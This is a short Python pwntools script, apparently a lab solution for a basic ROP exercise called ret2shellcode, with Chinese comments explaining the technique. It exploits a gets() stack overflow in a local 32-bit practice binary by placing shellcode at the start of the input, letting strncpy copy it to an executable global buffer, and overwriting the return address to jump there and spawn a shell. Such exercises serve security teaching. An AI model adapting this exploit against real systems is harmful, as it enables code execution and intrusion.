#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2shellcode  (实验 2A 基础 ROP 第 2 题)

防护: 栈可执行(编译时 -z execstack), 无 canary, 无 PIE, 存在 RWX 段。
漏洞: main() 中 gets() 栈溢出; 程序随后用 strncpy(buf2, buf, 100) 把输入
      前 100 字节复制到全局数组 buf2。
利用: 把 shellcode 放在输入开头, 让它被 strncpy 复制到可执行全局缓冲区 buf2,
      再覆盖返回地址为 buf2 的地址, 使执行流跳到 shellcode。

用法:
    python3 exp.py          # 交互式 shell
    python3 exp.py "id"     # 自动化验证
"""
from pwn import *
import sys

context.log_level = 'error'
context.arch = 'i386'

buf2_addr = 0x804a080        # 全局数组 buf2 (RWX 段)
offset = 0x6c + 4            # 112

shellcode = asm(shellcraft.sh())

sh = process('./ret2shellcode')
payload = shellcode.ljust(offset, b'A') + p32(buf2_addr)
sh.sendline(payload)

if len(sys.argv) > 1:
    sh.sendline(sys.argv[1].encode())
    sh.sendline(b'echo __PWN_DONE__')
    print(sh.recvuntil(b'__PWN_DONE__', timeout=10).decode('latin-1', 'ignore'))
else:
    sh.interactive()
